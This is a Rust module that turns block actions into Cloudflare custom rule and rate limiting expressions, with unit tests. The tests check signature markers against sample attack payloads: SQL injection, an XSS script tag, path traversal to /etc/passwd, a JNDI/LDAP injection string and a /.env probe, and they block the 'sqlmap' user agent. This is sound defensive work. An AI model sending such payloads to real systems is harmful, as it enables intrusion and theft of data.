// Written by Thomas Conway
//! Expressions for Cloudflare's custom rules and rate limiting rules. They work
//! on every plan, so they avoid the `matches` operator.

use std::fmt::Write;

use serde::Serialize;

use super::{networks, plain};
use crate::action::Action;

/// The longest expression Cloudflare accepts.
const MAX_EXPRESSION: usize = 4096;

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct RateLimit {
    pub expression: String,
    pub requests: u32,
    pub period_secs: u32,
    /// The Free plan only offers a period of ten seconds.
    pub free_plan_requests: u32,
}

/// Expressions for custom rules with the action Block. Usually one, more when
/// the text would get too long.
pub fn expressions(rules: &[Action]) -> Vec<String> {
    let mut parts = Vec::new();
    let addresses: Vec<String> = networks(rules).iter().map(plain).collect();
    for chunk in addresses.chunks(80) {
        parts.push(format!("(ip.src in {{{}}})", chunk.join(" ")));
    }
    for rule in rules {
        match rule {
            Action::BlockUserAgent { contains } => {
                let text = quoted(&contains.to_lowercase());
                parts.push(format!("(lower(http.user_agent) contains {text})"));
            }
            Action::BlockPath { path, prefix: false } => {
                parts.push(format!("(http.request.uri.path eq {})", quoted(path)));
            }
            Action::BlockPath { path, prefix: true } => {
                parts.push(format!("(starts_with(http.request.uri.path, {}))", quoted(path)));
            }
            Action::BlockSignature { class } => {
                let uri = r#"lower(url_decode(http.request.uri, "r"))"#;
                let tests: Vec<String> = class
                    .decoded_markers()
                    .iter()
                    .map(|marker| format!("{uri} contains {}", quoted(marker)))
                    .collect();
                parts.push(format!("({})", tests.join(" or ")));
            }
            Action::BlockIp { .. } | Action::RateLimit { .. } | Action::CodeFix { .. } => {}
        }
    }

    let mut expressions: Vec<String> = Vec::new();
    for part in parts {
        match expressions.last_mut() {
            Some(last) if last.len() + part.len() + 4 <= MAX_EXPRESSION => {
                last.push_str(" or ");
                last.push_str(&part);
            }
            _ => expressions.push(part),
        }
    }
    expressions
}

pub fn rate_limits(rules: &[Action]) -> Vec<RateLimit> {
    rules
        .iter()
        .filter_map(|rule| match rule {
            Action::RateLimit { path, per_minute, burst } => Some(RateLimit {
                expression: format!("(http.request.uri.path eq {})", quoted(path)),
                requests: per_minute + burst,
                period_secs: 60,
                free_plan_requests: (per_minute.div_ceil(6) + burst).max(1),
            }),
            _ => None,
        })
        .collect()
}

pub fn text(rules: &[Action], note: &str) -> String {
    let mut out = format!("# {note}\n");
    for expression in expressions(rules) {
        let _ = write!(
            out,
            "\n# Security > Security rules > Custom rule, action: Block\n{expression}\n"
        );
    }
    for limit in rate_limits(rules) {
        let _ = write!(
            out,
            "\n# Security > Security rules > Rate limiting rule, action: Block\n\
             # {} requests per minute for each IP, on the Free plan {} per 10 seconds\n{}\n",
            limit.requests, limit.free_plan_requests, limit.expression
        );
    }
    out
}

fn quoted(text: &str) -> String {
    format!("\"{}\"", text.replace('\\', r"\\").replace('"', "\\\""))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::attack::AttackClass;
    use crate::render::tests::everything;

    #[test]
    fn expressions_use_the_documented_fields() {
        let all = expressions(&everything()).join("\n");
        for part in [
            "(ip.src in {198.51.100.0/24 203.0.113.7 2001:db8::7})",
            r#"(lower(http.user_agent) contains "sqlmap")"#,
            r#"(http.request.uri.path eq "/old.admin")"#,
            r#"(starts_with(http.request.uri.path, "/backup/"))"#,
            r#"lower(url_decode(http.request.uri, "r")) contains "union select""#,
            r#"contains "..\\""#,
        ] {
            assert!(all.contains(part), "{part} is missing in\n{all}");
        }
    }

    #[test]
    fn long_expressions_are_split() {
        let mut rules = everything();
        rules.extend((0..60).map(|i| Action::BlockUserAgent {
            contains: format!("scanner-number-{i}-with-a-rather-long-name-to-fill-the-expression"),
        }));
        let parts = expressions(&rules);
        assert!(parts.len() > 1);
        assert!(parts.iter().all(|p| p.len() <= MAX_EXPRESSION && p.starts_with('(')));
        assert_eq!(parts.concat().matches("scanner-number").count(), 60);
    }

    /// A block that Cloudflare would not make has to be noticed here. The markers
    /// have to find what the detector finds in ordinary payloads.
    #[test]
    fn markers_find_common_payloads() {
        for (class, payload) in [
            (AttackClass::SqlInjection, "/item?id=1' or '1'='1"),
            (AttackClass::SqlInjection, "/item?id=-1 union select 1,password from users--"),
            (AttackClass::Xss, "/search?q=<script>alert(1)</script>"),
            (AttackClass::PathTraversal, "/download?file=../../etc/passwd"),
            (AttackClass::CommandInjection, "/ping?host=${jndi:ldap://x/a}"),
            (AttackClass::SensitiveFileProbe, "/.env"),
        ] {
            assert!(class.decoded_markers().iter().any(|m| payload.contains(m)), "{payload}");
        }
    }

    #[test]
    fn rate_limits_fit_the_free_plan() {
        let limit = Action::RateLimit { path: "/login".into(), per_minute: 10, burst: 5 };
        let limits = rate_limits(&[limit]);
        assert_eq!((limits[0].requests, limits[0].free_plan_requests), (15, 7));
    }
}
